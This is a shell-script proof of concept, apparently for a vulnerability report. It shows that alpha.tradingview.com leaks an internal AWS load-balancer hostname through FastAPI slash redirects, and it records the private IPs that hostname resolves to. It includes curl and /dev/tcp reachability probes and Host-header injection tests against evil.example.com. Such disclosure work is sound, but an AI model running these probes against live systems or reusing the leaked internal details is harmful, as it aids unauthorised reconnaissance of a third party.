# FastAPI redirect_slashes → Location 绝对 URL → 内部 ALB 主机名 / 私有 IP 泄露
# 实测目标：alpha.tradingview.com（TradingView 内部业务 API，server: tv，AWS internal ALB 后端）
# 零凭据、只读 GET；一律 --noproxy '*' 直连

H='https://alpha.tradingview.com'

# ---------- 1) 一击定性 ----------
curl -sS --noproxy '*' -o /dev/null -D - "$H/api/auth/me/"
# 实测回显：
#   HTTP/2 307
#   location: http://internal-alb-ihub-echo-int-1763826171.us-west-2.elb.amazonaws.com/api/auth/me
#   server: tv
#   via: 443
#   x-cache-level: hit1

# 全部 /api/* 路由同形（Location 主机名一致）：
for p in /api/auth/me/ /api/auth/alpha-session/ /api/profile/ \
         /api/tv-mcp/status/ /api/smart-search/dashboards/ ; do
  printf '%-34s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -D - "$H$p" | grep -i '^location:' | tr -d '\r'
done

# ---------- 2) 内部主机名 → 私有 IP ----------
dig +short internal-alb-ihub-echo-int-1763826171.us-west-2.elb.amazonaws.com @1.1.1.1
# 实测：10.87.19.182
#       10.87.23.104
# （AWS internal ALB 在公共 DNS 登记 RFC1918 地址属正常行为，但也因此把内网网段一并暴露）

# ---------- 3) 可达性上限对照 ----------
curl -m 6 --noproxy '*' http://10.87.19.182/
# 实测：curl: (28) Connection timed out after 6005 milliseconds
for ip in 10.87.19.182 10.87.23.104; do
  timeout 4 bash -c "echo > /dev/tcp/$ip/443" 2>/dev/null && echo "$ip:443 open" || echo "$ip:443 unreachable"
done
# 结论：私有地址外部不可达 → 仅信息泄露（内部服务命名 ihub/echo-int + region + 内网网段）

# ---------- 4) 排除 Host 头注入 ----------
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -H 'Host: evil.example.com' "$H/api/auth/me/"
#   实测：421 Misdirected Request
curl -sS --noproxy '*' -o /dev/null -D - -H 'X-Forwarded-Host: evil.example.com' "$H/api/auth/me/" | grep -i '^location:'
#   实测：location 仍为 internal-alb-ihub-echo-int-...amazonaws.com → 不可被攻击者改写为自控域

# ---------- 指纹对照 ----------
# TLS：CN=*.tradingview.com (O=TradingView, Inc.)；正常响应 server: tv
# 说明泄露出的 internal-alb-* 确为服务方内部基础设施，而非第三方注入内容